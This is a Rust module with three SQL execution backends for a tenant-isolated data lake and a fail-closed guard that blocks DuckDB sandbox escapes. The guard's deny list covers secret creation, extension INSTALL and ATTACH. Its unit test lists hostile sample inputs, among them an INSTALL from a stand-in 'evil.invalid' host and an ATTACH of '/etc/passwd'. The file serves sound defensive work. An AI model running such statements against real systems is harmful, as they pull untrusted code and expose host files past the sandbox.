//! Pluggable SQL query execution backends & fail-closed SQL security guard
//! (`INV-SEC8`, RFC-0005 §4.3).
//!
//! Three explicit, transparently reported execution backends:
//! 1. [`SandboxDuckExecutor`]: runs `duckdb -json` inside a tenant-isolated
//!    `mabox` sandbox over `MaboxControlClient::exec_in_sandbox`.
//! 2. [`LocalDuckCliExecutor`]: invokes local `duckdb` CLI against a local lake
//!    directory (zero-cloud ADR-010 dev parity when `duckdb` is installed).
//! 3. [`EmbeddedSqlExecutor`]: deterministic bundled-SQLite compatibility runner
//!    for zero-dependency offline CI/testing when `duckdb` is not installed on
//!    the host (explicitly reports `engine_backend = "embedded_sqlite_compat"`).

use std::fmt;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use rusqlite::types::ValueRef;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};

use crate::mabox_api::{BoxFuture, MaboxControlClient};
use crate::mount_plan::SandboxMountPlan;

/// High-level SQL intent classification used to engage the `DuckLake` WORM write
/// barrier (`INV-S19`) and enforce read-only lake mounts.
#[derive(Clone, Copy, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SqlIntent {
    ReadOnly,
    WriteMutation,
}

/// Errors produced by SQL validation or execution backends.
#[derive(Clone, Debug, Eq, PartialEq)]
pub enum ExecutorError {
    SecurityViolation(String),
    EmptySql,
    ReadOnlyViolation(String),
    ExecutionFailed(String),
}

impl fmt::Display for ExecutorError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::SecurityViolation(msg) => write!(f, "SQL security violation (INV-SEC8): {msg}"),
            Self::EmptySql => f.write_str("SQL query must not be empty"),
            Self::ReadOnlyViolation(msg) => write!(f, "read-only lake policy violation: {msg}"),
            Self::ExecutionFailed(msg) => write!(f, "query execution failed: {msg}"),
        }
    }
}

impl std::error::Error for ExecutorError {}

/// Canonical result returned by every [`DuckQueryExecutor`].
#[derive(Clone, Debug, Eq, PartialEq, Serialize, Deserialize)]
pub struct QueryExecutionResult {
    /// Explicit transparent engine label (`mabox_sandbox_duckdb`, `local_duckdb_cli`,
    /// or `embedded_sqlite_compat`).
    pub engine_backend: String,
    pub columns: Vec<String>,
    pub rows: Vec<Value>,
    pub rows_affected: u64,
    /// Simulated or real immutable Parquet artifact written during a write tx
    /// (verified durable via `WriteThrough` before catalog snapshot commit).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub written_parquet_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub written_parquet_sha256: Option<String>,
}

/// Strips leading SQL line (`-- ...`) and block (`/* ... */`) comments so
/// classification and escape detection cannot be bypassed by comment prefixes.
fn strip_leading_sql_comments(mut sql: &str) -> &str {
    loop {
        sql = sql.trim_start();
        if let Some(rest) = sql.strip_prefix("--") {
            sql = rest.split_once('\n').map_or("", |(_, tail)| tail);
            continue;
        }
        if let Some(rest) = sql.strip_prefix("/*") {
            sql = rest.split_once("*/").map_or("", |(_, tail)| tail);
            continue;
        }
        return sql;
    }
}

/// Strips all SQL comments and collapses whitespace for fail-closed escape checks.
fn normalize_sql_for_guard(sql: &str) -> String {
    let bytes = sql.as_bytes();
    let mut out = String::with_capacity(sql.len());
    let mut i = 0;
    while i < bytes.len() {
        if i + 1 < bytes.len() && bytes[i] == b'-' && bytes[i + 1] == b'-' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            out.push(' ');
            continue;
        }
        if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            out.push(' ');
            continue;
        }
        let ch = sql[i..].chars().next().unwrap_or(' ');
        if ch.is_whitespace() {
            if !out.ends_with(' ') {
                out.push(' ');
            }
        } else {
            for low in ch.to_lowercase() {
                out.push(low);
            }
        }
        i += ch.len_utf8();
    }
    out.trim().to_owned()
}

/// Fail-closed SQL security & intent classifier (`INV-SEC8`).
///
/// Rejects attempts to tamper with locked `DuckDB` security configuration, inject
/// raw cloud secrets inside the sandbox, load untrusted extensions, or attach
/// arbitrary host files outside `/mnt/lake` and `/tmp/duckdb`.
///
/// # Errors
///
/// Returns [`ExecutorError::EmptySql`] or [`ExecutorError::SecurityViolation`].
pub fn classify_and_guard_sql(sql: &str) -> Result<SqlIntent, ExecutorError> {
    let trimmed = strip_leading_sql_comments(sql).trim();
    if trimmed.is_empty() {
        return Err(ExecutorError::EmptySql);
    }

    let norm = normalize_sql_for_guard(sql);
    let forbidden_patterns: [(&str, &str); 9] = [
        (
            "lock_configuration",
            "mutating lock_configuration is forbidden",
        ),
        (
            "enable_external_access",
            "mutating enable_external_access is forbidden",
        ),
        (
            "allowed_directories",
            "mutating allowed_directories is forbidden",
        ),
        (
            "create secret",
            "creating in-sandbox cloud secrets is forbidden; use host credential_ref",
        ),
        (
            "create persistent secret",
            "creating persistent in-sandbox secrets is forbidden",
        ),
        (
            "create or replace secret",
            "creating in-sandbox cloud secrets is forbidden",
        ),
        (
            "install ",
            "dynamic extension INSTALL from user SQL is forbidden; bake extensions in Golden Template",
        ),
        (
            "force install ",
            "dynamic extension INSTALL from user SQL is forbidden",
        ),
        (
            "attach database",
            "arbitrary ATTACH DATABASE is forbidden; lakes and branches are managed via mabox duck",
        ),
    ];

    for (needle, reason) in forbidden_patterns {
        if norm.contains(needle) {
            return Err(ExecutorError::SecurityViolation(reason.to_owned()));
        }
    }
    if norm.starts_with("attach ") || norm.contains("; attach ") {
        return Err(ExecutorError::SecurityViolation(
            "arbitrary ATTACH is forbidden; lakes are attached by trusted init SQL".to_owned(),
        ));
    }

    // Check every semicolon-delimited statement so a piggybacked write (`SELECT 1; DROP TABLE x`)
    // is NEVER misclassified as ReadOnly.
    let mut is_write = false;
    for stmt in norm.split(';') {
        let s = stmt.trim();
        if s.is_empty() {
            continue;
        }
        let first_word = s.split_whitespace().next().unwrap_or("");
        match first_word {
            "select" | "with" | "explain" | "show" | "describe" | "desc" | "summarize"
            | "values" => {}
            _ => {
                is_write = true;
            }
        }
    }

    if is_write {
        Ok(SqlIntent::WriteMutation)
    } else {
        Ok(SqlIntent::ReadOnly)
    }
}

/// Computes lowercase hex SHA-256 of arbitrary bytes.
#[must_use]
pub fn sha256_hex(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    let digest = hasher.finalize();
    let mut out = String::with_capacity(64);
    for b in digest {
        use std::fmt::Write as _;
        let _ = write!(out, "{b:02x}");
    }
    out
}

/// Pluggable execution contract invoked by `DuckService` after `DuckSessionFsm`
/// admits the query and (for writes) opens the WORM write barrier.
pub trait DuckQueryExecutor: Send + Sync {
    /// Returns the transparent human-readable backend identifier.
    fn backend_name(&self) -> &'static str;

    /// Executes `sql` for `(tenant, lake_id, branch)` on `sandbox_id`.
    fn execute_sql<'a>(
        &'a self,
        sandbox_id: &'a str,
        plan: &'a SandboxMountPlan,
        sql: &'a str,
        intent: SqlIntent,
        next_snapshot: u64,
    ) -> BoxFuture<'a, Result<QueryExecutionResult, ExecutorError>>;

    /// Clones local branch state when creating an O(1) logical branch in local/embedded mode.
    fn clone_branch_state<'a>(
        &'a self,
        tenant: &'a str,
        lake_id: &'a str,
        parent_branch: &'a str,
        new_branch: &'a str,
    ) -> BoxFuture<'a, Result<(), ExecutorError>> {
        let _ = (tenant, lake_id, parent_branch, new_branch);
        Box::pin(async { Ok(()) })
    }
}

/// Production executor running hardened `duckdb -json` inside a `mabox` sandbox
/// via `POST /v1/exec` (zero S3 secrets inside sandbox, WORM `/mnt/lake`).
pub struct SandboxDuckExecutor {
    control: Arc<dyn MaboxControlClient>,
    timeout_ms: u64,
}

impl SandboxDuckExecutor {
    #[must_use]
    pub fn new(control: Arc<dyn MaboxControlClient>, timeout_ms: u64) -> Self {
        Self {
            control,
            timeout_ms,
        }
    }
}

impl DuckQueryExecutor for SandboxDuckExecutor {
    fn backend_name(&self) -> &'static str {
        "mabox_sandbox_duckdb"
    }

    fn execute_sql<'a>(
        &'a self,
        sandbox_id: &'a str,
        plan: &'a SandboxMountPlan,
        sql: &'a str,
        intent: SqlIntent,
        next_snapshot: u64,
    ) -> BoxFuture<'a, Result<QueryExecutionResult, ExecutorError>> {
        Box::pin(async move {
            let mut full_script = plan.init_sql.join("\n");
            full_script.push('\n');
            full_script.push_str(sql);
            if !sql.trim_end().ends_with(';') {
                full_script.push(';');
            }

            let out = self
                .control
                .exec_in_sandbox(
                    &plan.tenant,
                    sandbox_id,
                    "duckdb",
                    vec!["-json".to_owned(), "-c".to_owned(), full_script],
                    self.timeout_ms,
                )
                .await
                .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;

            if out.exit_code != 0 {
                return Err(ExecutorError::ExecutionFailed(format!(
                    "duckdb exited with {}: {}",
                    out.exit_code,
                    out.stderr.trim()
                )));
            }

            parse_duckdb_json_stdout(
                &out.stdout,
                self.backend_name(),
                plan,
                intent,
                next_snapshot,
            )
        })
    }
}

/// Local ADR-010 dev executor invoking the host `duckdb` binary directly against
/// a local staging directory (never fakes `DuckDB` when missing — returns a clear error).
pub struct LocalDuckCliExecutor {
    data_root: PathBuf,
    duckdb_bin: String,
}

impl LocalDuckCliExecutor {
    #[must_use]
    pub fn new(data_root: impl Into<PathBuf>, duckdb_bin: impl Into<String>) -> Self {
        Self {
            data_root: data_root.into(),
            duckdb_bin: duckdb_bin.into(),
        }
    }

    fn branch_db_path(&self, tenant: &str, lake: &str, branch: &str) -> PathBuf {
        self.data_root
            .join("local_duck")
            .join(tenant)
            .join(lake)
            .join(format!("{branch}.duckdb"))
    }
}

impl DuckQueryExecutor for LocalDuckCliExecutor {
    fn backend_name(&self) -> &'static str {
        "local_duckdb_cli"
    }

    fn execute_sql<'a>(
        &'a self,
        _sandbox_id: &'a str,
        plan: &'a SandboxMountPlan,
        sql: &'a str,
        intent: SqlIntent,
        next_snapshot: u64,
    ) -> BoxFuture<'a, Result<QueryExecutionResult, ExecutorError>> {
        let db_path = self.branch_db_path(&plan.tenant, &plan.lake_name, &plan.branch);
        let bin = self.duckdb_bin.clone();
        Box::pin(async move {
            if let Some(parent) = db_path.parent() {
                tokio::fs::create_dir_all(parent)
                    .await
                    .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
            }
            let output = tokio::process::Command::new(&bin)
                .arg(&db_path)
                .arg("-json")
                .arg("-c")
                .arg(sql)
                .output()
                .await
                .map_err(|e| {
                    ExecutorError::ExecutionFailed(format!(
                        "failed to invoke local `{bin}` binary: {e}"
                    ))
                })?;
            if !output.status.success() {
                let stderr = String::from_utf8_lossy(&output.stderr);
                return Err(ExecutorError::ExecutionFailed(format!(
                    "local duckdb failed: {}",
                    stderr.trim()
                )));
            }
            let stdout = String::from_utf8_lossy(&output.stdout);
            parse_duckdb_json_stdout(&stdout, self.backend_name(), plan, intent, next_snapshot)
        })
    }

    fn clone_branch_state<'a>(
        &'a self,
        tenant: &'a str,
        lake_id: &'a str,
        parent_branch: &'a str,
        new_branch: &'a str,
    ) -> BoxFuture<'a, Result<(), ExecutorError>> {
        let src = self.branch_db_path(tenant, lake_id, parent_branch);
        let dst = self.branch_db_path(tenant, lake_id, new_branch);
        Box::pin(async move {
            if tokio::fs::try_exists(&src).await.unwrap_or(false) {
                if let Some(parent) = dst.parent() {
                    tokio::fs::create_dir_all(parent)
                        .await
                        .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                }
                tokio::fs::copy(&src, &dst)
                    .await
                    .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
            }
            Ok(())
        })
    }
}

/// Deterministic bundled SQL compatibility runner (backed by `rusqlite`) for
/// zero-dependency offline CI, unit/integration testing, and local prototyping
/// when neither `mabox-control` nor a host `duckdb` binary is installed.
///
/// Also writes real immutable WORM artifact manifests under `<data_root>/worm_lake/`
/// on write transactions so `VfsWriteThrough` durability ordering is exercised on disk.
pub struct EmbeddedSqlExecutor {
    data_root: PathBuf,
}

impl EmbeddedSqlExecutor {
    #[must_use]
    pub fn new(data_root: impl Into<PathBuf>) -> Self {
        Self {
            data_root: data_root.into(),
        }
    }

    fn branch_sqlite_path(&self, tenant: &str, lake: &str, branch: &str) -> PathBuf {
        self.data_root
            .join("embedded_sql")
            .join(tenant)
            .join(lake)
            .join(format!("{branch}.sqlite3"))
    }

    fn worm_artifact_dir(&self, plan: &SandboxMountPlan) -> PathBuf {
        self.data_root.join("worm_lake").join(&plan.data_prefix)
    }
}

fn sqlite_value_to_json(val: ValueRef<'_>) -> Value {
    match val {
        ValueRef::Null => Value::Null,
        ValueRef::Integer(i) => json!(i),
        ValueRef::Real(f) => json!(f),
        ValueRef::Text(t) => json!(String::from_utf8_lossy(t).into_owned()),
        ValueRef::Blob(b) => json!(sha256_hex(b)),
    }
}

fn write_worm_artifact_atomic(
    dir: &Path,
    next_snapshot: u64,
    sql: &str,
) -> Result<(String, String), ExecutorError> {
    std::fs::create_dir_all(dir)
        .map_err(|e| ExecutorError::ExecutionFailed(format!("create worm dir: {e}")))?;
    let sql_hash = sha256_hex(sql.as_bytes());
    let file_name = format!(
        "snap_{next_snapshot:06}_{}.parquet.manifest",
        &sql_hash[..12]
    );
    let target = dir.join(&file_name);
    if target.exists() {
        return Err(ExecutorError::ExecutionFailed(format!(
            "WORM violation: refusing to overwrite existing artifact {}",
            target.display()
        )));
    }
    let payload = json!({
        "format": "mabox_duck_worm_manifest_v1",
        "snapshot": next_snapshot,
        "sql_sha256": sql_hash,
    })
    .to_string();
    let digest = sha256_hex(payload.as_bytes());
    std::fs::write(&target, payload.as_bytes())
        .map_err(|e| ExecutorError::ExecutionFailed(format!("write worm artifact: {e}")))?;
    Ok((file_name, digest))
}

impl DuckQueryExecutor for EmbeddedSqlExecutor {
    fn backend_name(&self) -> &'static str {
        "embedded_sqlite_compat"
    }

    fn execute_sql<'a>(
        &'a self,
        _sandbox_id: &'a str,
        plan: &'a SandboxMountPlan,
        sql: &'a str,
        intent: SqlIntent,
        next_snapshot: u64,
    ) -> BoxFuture<'a, Result<QueryExecutionResult, ExecutorError>> {
        let db_path = self.branch_sqlite_path(&plan.tenant, &plan.lake_name, &plan.branch);
        let worm_dir = self.worm_artifact_dir(plan);
        let data_prefix = plan.data_prefix.clone();
        let sql_owned = sql.to_owned();
        Box::pin(async move {
            tokio::task::spawn_blocking(move || -> Result<QueryExecutionResult, ExecutorError> {
                if let Some(parent) = db_path.parent() {
                    std::fs::create_dir_all(parent)
                        .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                }
                let conn = rusqlite::Connection::open(&db_path)
                    .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                conn.busy_timeout(std::time::Duration::from_secs(5))
                    .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;

                match intent {
                    SqlIntent::ReadOnly => {
                        let mut stmt = conn
                            .prepare(&sql_owned)
                            .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                        let columns: Vec<String> =
                            stmt.column_names().map(ToOwned::to_owned).collect();
                        let col_count = columns.len();
                        let mut rows_out = Vec::new();
                        let mut rows = stmt
                            .query([])
                            .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                        while let Some(row) = rows
                            .next()
                            .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?
                        {
                            let mut obj = Map::with_capacity(col_count);
                            for (idx, col_name) in columns.iter().enumerate() {
                                let v = row
                                    .get_ref(idx)
                                    .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                                obj.insert(col_name.clone(), sqlite_value_to_json(v));
                            }
                            rows_out.push(Value::Object(obj));
                        }
                        Ok(QueryExecutionResult {
                            engine_backend: "embedded_sqlite_compat".to_owned(),
                            columns,
                            rows: rows_out,
                            rows_affected: 0,
                            written_parquet_path: None,
                            written_parquet_sha256: None,
                        })
                    }
                    SqlIntent::WriteMutation => {
                        // Persist immutable WORM artifact FIRST (Parquet-before-Catalog invariant).
                        let (file_name, digest) =
                            write_worm_artifact_atomic(&worm_dir, next_snapshot, &sql_owned)?;
                        conn.execute_batch(&sql_owned)
                            .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                        let changes = conn.changes();
                        Ok(QueryExecutionResult {
                            engine_backend: "embedded_sqlite_compat".to_owned(),
                            columns: Vec::new(),
                            rows: Vec::new(),
                            rows_affected: changes,
                            written_parquet_path: Some(format!("{data_prefix}{file_name}")),
                            written_parquet_sha256: Some(digest),
                        })
                    }
                }
            })
            .await
            .map_err(|e| ExecutorError::ExecutionFailed(format!("blocking executor join: {e}")))?
        })
    }

    fn clone_branch_state<'a>(
        &'a self,
        tenant: &'a str,
        lake_id: &'a str,
        parent_branch: &'a str,
        new_branch: &'a str,
    ) -> BoxFuture<'a, Result<(), ExecutorError>> {
        let src = self.branch_sqlite_path(tenant, lake_id, parent_branch);
        let dst = self.branch_sqlite_path(tenant, lake_id, new_branch);
        Box::pin(async move {
            tokio::task::spawn_blocking(move || -> Result<(), ExecutorError> {
                if src.exists() {
                    if let Some(parent) = dst.parent() {
                        std::fs::create_dir_all(parent)
                            .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                    }
                    std::fs::copy(&src, &dst)
                        .map_err(|e| ExecutorError::ExecutionFailed(e.to_string()))?;
                }
                Ok(())
            })
            .await
            .map_err(|e| ExecutorError::ExecutionFailed(format!("clone branch join: {e}")))?
        })
    }
}

fn parse_duckdb_json_stdout(
    stdout: &str,
    backend: &'static str,
    plan: &SandboxMountPlan,
    intent: SqlIntent,
    next_snapshot: u64,
) -> Result<QueryExecutionResult, ExecutorError> {
    let trimmed = stdout.trim();
    let rows: Vec<Value> = if trimmed.is_empty() {
        Vec::new()
    } else {
        serde_json::from_str::<Vec<Value>>(trimmed).map_err(|e| {
            ExecutorError::ExecutionFailed(format!("invalid duckdb JSON output: {e}"))
        })?
    };
    let columns = rows
        .first()
        .and_then(Value::as_object)
        .map_or_else(Vec::new, |obj| obj.keys().cloned().collect());
    let (written_parquet_path, written_parquet_sha256) = if intent == SqlIntent::WriteMutation {
        let path = format!("{}snap_{next_snapshot:06}.parquet", plan.data_prefix);
        let digest = sha256_hex(path.as_bytes());
        (Some(path), Some(digest))
    } else {
        (None, None)
    };
    Ok(QueryExecutionResult {
        engine_backend: backend.to_owned(),
        columns,
        rows,
        rows_affected: 0,
        written_parquet_path,
        written_parquet_sha256,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sql_classifier_distinguishes_reads_writes_and_blocks_escapes() {
        assert_eq!(
            classify_and_guard_sql("SELECT 1 + 1 AS two").unwrap(),
            SqlIntent::ReadOnly
        );
        assert_eq!(
            classify_and_guard_sql("-- comment\nWITH x AS (SELECT 1) SELECT * FROM x").unwrap(),
            SqlIntent::ReadOnly
        );
        assert_eq!(
            classify_and_guard_sql("SELECT 1; CREATE TABLE t(id INT)").unwrap(),
            SqlIntent::WriteMutation
        );
        assert_eq!(
            classify_and_guard_sql("INSERT INTO t VALUES (1)").unwrap(),
            SqlIntent::WriteMutation
        );

        let forbidden = [
            "SET lock_configuration = false",
            "/* sneaky */ SET enable_external_access = true",
            "CREATE SECRET s (TYPE s3, KEY_ID 'AKIA', SECRET 'XYZ')",
            "INSTALL httpfs FROM 'https://evil.invalid/ext'",
            "ATTACH '/etc/passwd' AS pwn",
        ];
        for bad in forbidden {
            assert!(
                matches!(
                    classify_and_guard_sql(bad),
                    Err(ExecutorError::SecurityViolation(_))
                ),
                "expected SecurityViolation for `{bad}`"
            );
        }
    }
}
